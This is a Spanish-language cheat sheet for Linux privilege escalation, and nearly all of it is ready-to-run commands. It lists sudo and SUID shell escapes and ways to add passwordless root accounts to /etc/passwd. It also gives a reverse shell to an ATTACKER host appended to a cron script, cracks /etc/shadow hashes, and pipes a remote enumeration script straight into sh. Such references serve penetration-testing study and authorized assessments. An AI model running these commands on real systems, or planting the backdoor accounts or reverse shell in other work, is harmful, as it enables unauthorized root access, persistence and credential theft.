# 🐧 Privilege Escalation — Linux

**Tags:** privesc, linux, post-exploitation, escalation

---

## Enumeración Inicial

```bash
id && whoami && uname -a
cat /etc/os-release
cat /etc/passwd | grep -v nologin
sudo -l                          # Comandos sudo disponibles
find / -perm -u=s -type f 2>/dev/null  # SUID bits
find / -perm -g=s -type f 2>/dev/null  # SGID bits
cat /etc/crontab && crontab -l
ls -la /etc/cron.*
env
```

## SUDO sin Contraseña

```bash
# Listar
sudo -l

# GTFOBins — ejemplos
sudo find / -exec /bin/bash \;
sudo vim -c ':!/bin/bash'
sudo python3 -c 'import os; os.system("/bin/bash")'
sudo awk 'BEGIN {system("/bin/bash")}'
sudo nmap --interactive → !sh
sudo less /etc/passwd → !/bin/bash
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash
```

## SUID Explotables

```bash
# Buscar
find / -perm -4000 -type f 2>/dev/null

# Exploits comunes (GTFOBins)
# /usr/bin/find
./find . -exec /bin/bash -p \;

# /usr/bin/vim
./vim -c ':py import os; os.execl("/bin/bash","bash","-p")'

# /usr/bin/python
./python -c 'import os; os.setuid(0); os.system("/bin/bash")'

# /usr/bin/cp — sobrescribir /etc/passwd
echo "hacker::0:0::/root:/bin/bash" >> /tmp/passwd
cp /tmp/passwd /etc/passwd
```

## Cron Jobs

```bash
# Editar script con permisos de escritura
ls -la /path/to/cron_script.sh
echo "bash -i >& /dev/tcp/ATTACKER/4444 0>&1" >> /path/to/cron_script.sh
```

## Capabilities

```bash
getcap -r / 2>/dev/null

# python3 cap_setuid
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# perl cap_setuid
perl -e 'use POSIX; POSIX::setuid(0); exec "/bin/bash";'
```

## Weak File Permissions

```bash
# /etc/passwd escribible
echo "root2::0:0:root:/root:/bin/bash" >> /etc/passwd
su root2

# /etc/shadow legible
cat /etc/shadow | grep root
hashcat -m 1800 hash.txt rockyou.txt
```

## Herramientas de Enumeración Automática

```bash
curl -sL https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh
python3 -m http.server 8080  # En attacker
wget http://ATTACKER:8080/linpeas.sh && chmod +x linpeas.sh && ./linpeas.sh

# LinEnum
./LinEnum.sh -r report -e /tmp/ -t

# linux-smart-enumeration
./lse.sh -l 2
```

## Referencias

- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Linux%20-%20Privilege%20Escalation.md
- https://gtfobins.github.io/
- https://book.hacktricks.xyz/linux-hardening/privilege-escalation
